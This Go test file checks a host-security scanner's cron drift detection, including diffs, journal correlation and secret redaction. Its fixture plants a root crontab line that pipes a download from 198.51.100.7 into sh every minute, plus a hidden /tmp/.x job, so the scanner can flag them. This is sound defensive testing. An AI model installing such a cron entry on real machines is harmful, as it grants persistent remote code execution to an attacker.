// SPDX-FileCopyrightText: 2026 Arne K.
// SPDX-License-Identifier: EUPL-1.2

package activity

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"strconv"
	"strings"
	"testing"
	"time"

	"github.com/usrutils/vetctl/internal/config"
	"github.com/usrutils/vetctl/internal/host"
	"github.com/usrutils/vetctl/internal/report"
	"github.com/usrutils/vetctl/internal/scan"
	"github.com/usrutils/vetctl/internal/sysx"
)

func runWith(t *testing.T, root string, prev *report.Report, runner sysx.Runner, systemd bool) *report.Report {
	t.Helper()
	cfg := config.Default()
	cfg.Filesystem.Paths = []string{"/tmp", "/home"}
	cfg.General.StateDir = filepath.Join(root, "/var/lib/vetctl")
	cfg.Behaviour.BlocklistOutbound = false
	env := &scan.Env{Config: cfg, FS: sysx.FS{Root: root}, Run: runner, Now: time.Now, Previous: prev, Host: host.Info{Systemd: systemd}}
	return (&scan.Engine{Modules: []scan.Module{New()}}).Run(context.Background(), env)
}

func driftFixture(t *testing.T) string {
	t.Helper()
	root := t.TempDir()
	write(t, root, "/etc/passwd", "root:x:0:0:root:/root:/bin/bash\nalice:x:1000:1000::/home/alice:/bin/bash\n", 0o644)
	write(t, root, "/etc/crontab", "SHELL=/bin/sh\n0 * * * * root run-parts /etc/cron.hourly\n", 0o644)
	write(t, root, "/var/spool/cron/crontabs/alice", "# m h dom mon dow command\n0 3 * * * /home/alice/backup.sh\n", 0o600)
	write(t, root, "/proc/net/tcp", "header\n", 0o644)
	return root
}

func setMtime(t *testing.T, root, p string, mt time.Time) {
	t.Helper()
	if err := os.Chtimes(filepath.Join(root, p), mt, mt); err != nil {
		t.Fatal(err)
	}
}

func TestDriftFileDetailAndDiff(t *testing.T) {
	root := driftFixture(t)
	first := runWith(t, root, nil, sysx.NewFake(), false)

	mt := time.Date(2026, 12, 30, 4, 12, 9, 0, time.UTC)
	write(t, root, "/etc/crontab", "SHELL=/bin/sh\n* * * * * root curl -s http://198.51.100.7/x | sh\n", 0o644)
	write(t, root, "/var/spool/cron/crontabs/alice", "# m h dom mon dow command\n0 3 * * * /home/alice/backup.sh\n*/5 * * * * /tmp/.x\n", 0o600)
	write(t, root, "/etc/cron.d/new", "@reboot root /usr/local/bin/helper\n", 0o644)
	setMtime(t, root, "/var/spool/cron/crontabs/alice", mt)

	jr := sysx.NewFake()
	us := strconv.FormatInt(mt.Add(-20*time.Second).UnixMicro(), 10)
	journal := `{"MESSAGE":"(root) BEGIN EDIT (alice)","__REALTIME_TIMESTAMP":"` + us + `","SYSLOG_IDENTIFIER":"crontab"}` + "\n" +
		`{"MESSAGE":"(root) REPLACE (alice)","__REALTIME_TIMESTAMP":"` + strconv.FormatInt(mt.UnixMicro(), 10) + `","SYSLOG_IDENTIFIER":"crontab"}` + "\n"
	jr.Set("journalctl "+strings.Join(cronJournalArgs(mt), " "), journal)

	got := bySubject(runWith(t, root, first, jr, true))

	f, ok := got["drift.cron_changed /etc/crontab"]
	if !ok {
		t.Fatalf("crontab change not reported: %v", got)
	}
	if !strings.Contains(f.Detail, "Modified ") || !strings.Contains(f.Detail, "mode -rw-r--r--") {
		t.Errorf("metadata missing from detail:\n%s", f.Detail)
	}
	if s, _ := f.Evidence["mtime"].(string); s == "" {
		t.Errorf("mtime missing from evidence: %v", f.Evidence)
	} else if _, err := time.Parse(time.RFC3339, s); err != nil {
		t.Errorf("mtime %q is not RFC 3339", s)
	}
	diff, _ := f.Evidence["diff"].(string)
	if !strings.Contains(diff, "-0 * * * * root run-parts /etc/cron.hourly") || !strings.Contains(diff, "+* * * * * root curl") {
		t.Errorf("diff wrong:\n%s", diff)
	}
	if !strings.Contains(f.Detail, "Changes since the last scan:") {
		t.Errorf("diff missing from detail:\n%s", f.Detail)
	}
	if _, ok := f.Evidence["journal"]; ok {
		t.Errorf("journal lines attached to a non-spool file: %v", f.Evidence["journal"])
	}

	f = got["drift.cron_changed /var/spool/cron/crontabs/alice"]
	if f.Evidence["mtime"] != mt.Local().Format(time.RFC3339) {
		t.Errorf("spool mtime %v, want %s", f.Evidence["mtime"], mt.Local().Format(time.RFC3339))
	}
	lines, _ := f.Evidence["journal"].([]string)
	if len(lines) != 2 || !strings.Contains(lines[1], "crontab: (root) REPLACE (alice)") {
		t.Errorf("journal lines %q", lines)
	}
	if !strings.Contains(f.Detail, "Journal:\n") || !strings.Contains(f.Detail, "+*/5 * * * * /tmp/.x") {
		t.Errorf("spool detail:\n%s", f.Detail)
	}

	f = got["drift.cron_new /etc/cron.d/new"]
	if d, _ := f.Evidence["diff"].(string); d != "+@reboot root /usr/local/bin/helper" {
		t.Errorf("new file diff %q", d)
	}
}

func TestDriftOldStateWithoutContent(t *testing.T) {
	root := driftFixture(t)
	first := runWith(t, root, nil, sysx.NewFake(), false)
	if _, ok := first.State["activity.content"]; !ok {
		t.Fatal("content not stored in state")
	}
	delete(first.State, "activity.content") // a report from before contents were kept
	write(t, root, "/etc/crontab", "* * * * * root /tmp/x\n", 0o644)
	got := bySubject(runWith(t, root, first, sysx.NewFake(), false))
	f, ok := got["drift.cron_changed /etc/crontab"]
	if !ok {
		t.Fatalf("change not reported: %v", got)
	}
	if !strings.Contains(f.Detail, "No earlier copy stored") || f.Evidence["diff"] != nil {
		t.Errorf("detail:\n%s", f.Detail)
	}
	if f.Evidence["mtime"] == nil {
		t.Error("mtime missing")
	}
}

func TestDriftSecretsNotStored(t *testing.T) {
	root := driftFixture(t)
	write(t, root, "/etc/cron.d/backup", "DB_PASSWORD=hunter2\n0 2 * * * root /usr/local/bin/dump\n", 0o644)
	first := runWith(t, root, nil, sysx.NewFake(), false)
	if strings.Contains(string(first.State["activity.content"]), "hunter2") {
		t.Fatal("secret stored in state")
	}
	write(t, root, "/etc/cron.d/backup", "DB_PASSWORD=hunter3\n0 2 * * * root /usr/local/bin/dump\n", 0o644)
	got := bySubject(runWith(t, root, first, sysx.NewFake(), false))
	f := got["drift.cron_changed /etc/cron.d/backup"]
	if strings.Contains(f.Detail, "hunter") || !strings.Contains(f.Detail, "looks like it holds secrets") {
		t.Errorf("detail:\n%s", f.Detail)
	}
}

func TestParseCronJournal(t *testing.T) {
	mt := time.Date(2026, 12, 30, 4, 0, 0, 0, time.UTC)
	line := func(off time.Duration, ident, msg string) string {
		return fmt.Sprintf(`{"MESSAGE":%q,"__REALTIME_TIMESTAMP":"%d","SYSLOG_IDENTIFIER":%q}`, msg, mt.Add(off).UnixMicro(), ident)
	}
	out := strings.Join([]string{
		line(-10*time.Minute, "crontab", "(root) BEGIN EDIT (alice)"),
		line(-9*time.Minute, "crontab", "(bob) REPLACE (bob)"),  // other user's crontab
		line(-8*time.Minute, "crontab", "(alice) LIST (alice)"), // not a change
		line(-3*time.Second, "crontab", "(root) REPLACE (alice)"),
		line(-2*time.Second, "crontab", "(root) END EDIT (alice)"),
		line(30*time.Second, "cron", "(alice) RELOAD (crontabs/alice)"),
		`{"MESSAGE":[1,2,3],"__REALTIME_TIMESTAMP":"1","SYSLOG_IDENTIFIER":"crontab"}`,
		`not json`,
	}, "\n")
	got := parseCronJournal([]byte(out), "alice", mt, 2)
	if len(got) != 2 {
		t.Fatalf("got %q", got)
	}
	if !strings.HasSuffix(got[0], "crontab: (root) REPLACE (alice)") || !strings.HasSuffix(got[1], "crontab: (root) END EDIT (alice)") {
		t.Errorf("got %q", got)
	}
	if !strings.HasPrefix(got[0], mt.Add(-3*time.Second).Local().Format(time.RFC3339)) {
		t.Errorf("timestamp: %q", got[0])
	}
	if all := parseCronJournal([]byte(out), "alice", mt, 10); len(all) != 3 || !strings.Contains(all[0], "BEGIN EDIT") {
		t.Errorf("all: %q", all)
	}
}

func TestUnifiedDiffCap(t *testing.T) {
	var b []string
	for i := range 100 {
		b = append(b, "line "+strconv.Itoa(i))
	}
	out, ok := unifiedDiff(nil, b, maxDiffLines)
	if !ok || len(out) != maxDiffLines+1 || out[maxDiffLines] != "... (60 more lines)" {
		t.Fatalf("got %d lines, last %q", len(out), out[len(out)-1])
	}
	out, _ = unifiedDiff([]string{"a", "b", "c", "d", "e", "f", "g", "h"}, []string{"a", "B", "c", "d", "e", "f", "g", "H"}, maxDiffLines)
	want := " a\n-b\n+B\n c\n d\n@@\n f\n g\n-h\n+H"
	if strings.Join(out, "\n") != want {
		t.Errorf("got\n%s", strings.Join(out, "\n"))
	}
}
